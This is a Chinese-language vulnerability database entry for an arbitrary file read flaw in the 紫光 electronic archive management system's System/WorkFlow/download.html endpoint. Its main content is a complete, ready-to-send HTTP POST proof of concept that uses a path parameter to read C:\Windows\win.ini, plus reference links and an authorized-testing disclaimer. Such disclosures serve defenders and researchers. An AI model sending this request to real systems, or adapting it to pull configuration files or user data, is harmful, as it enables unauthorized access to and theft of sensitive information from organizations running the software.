---
title: 紫光电子档案管理系统 System/WorkFlow/download.html 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 紫光
product: 紫光电子档案管理系统
published: '2025-07-05 13:05:08'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c6627893-73ad-4992-9a55-956c42fc6f4b
biupoc_url: https://poc.biu.life/ti/Oj6N4MsmrO81Xq9AI7cE8oPLSXaHNGnzJ9Ls-uYiJPJaIRBs-c9mbKQHLvZP4s5eG0cYePsaEUSEoY1XvsRO_haQnE9VeQ6l4Bx9d-scKBXLO5gaqwO7YGGo_rymCV1KAcigJdAeMBZR0770uoucEg
references:
- https://rivers.chaitin.cn/vuldb/c6627893-73ad-4992-9a55-956c42fc6f4b
- https://github.com/kk12-30/2025hvv
- https://nosec.org/m/share/5890.html
- https://www.gm7.org/archives/4454
---

# 紫光电子档案管理系统 System/WorkFlow/download.html 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Oj6N4MsmrO81Xq9AI7cE8oPLSXaHNGnzJ9Ls-uYiJPJaIRBs-c9mbKQHLvZP4s5eG0cYePsaEUSEoY1XvsRO_haQnE9VeQ6l4Bx9d-scKBXLO5gaqwO7YGGo_rymCV1KAcigJdAeMBZR0770uoucEg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：紫光电子档案管理系统
- **收录日期**：2025-07-05 13:05:08
- **PoC 状态**：Public

## 描述

紫光电子档案管理系统 System/WorkFlow/download.html 路径存在任意文件读取漏洞。攻击者可获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。

## PoC

```http
POST /System/WorkFlow/download.html?path=C:\Windows\win.ini HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 387
Content-Type: multipart/form-data; boundary=----qhriwu7zbxvopwczt4pf
User-Agent: Mozilla/5.0 (Knoppix; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0
X-Requested-With: XMLHttpRequest

------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="userID"

admin
------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="fondsid"

1
------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="comid"

1
------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="token"

5117e82385cef4c12547fdd4c028b97a1-1
------qhriwu7zbxvopwczt4pf--
```

独立文件：[`pocs/2025/2025_紫光电子档案管理系统-system-workflow-download-html-任意文件读取漏洞.http`](../../pocs/2025/2025_紫光电子档案管理系统-system-workflow-download-html-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c6627893-73ad-4992-9a55-956c42fc6f4b
- https://rivers.chaitin.cn/vuldb/c6627893-73ad-4992-9a55-956c42fc6f4b
- https://github.com/kk12-30/2025hvv
- https://nosec.org/m/share/5890.html
- https://www.gm7.org/archives/4454
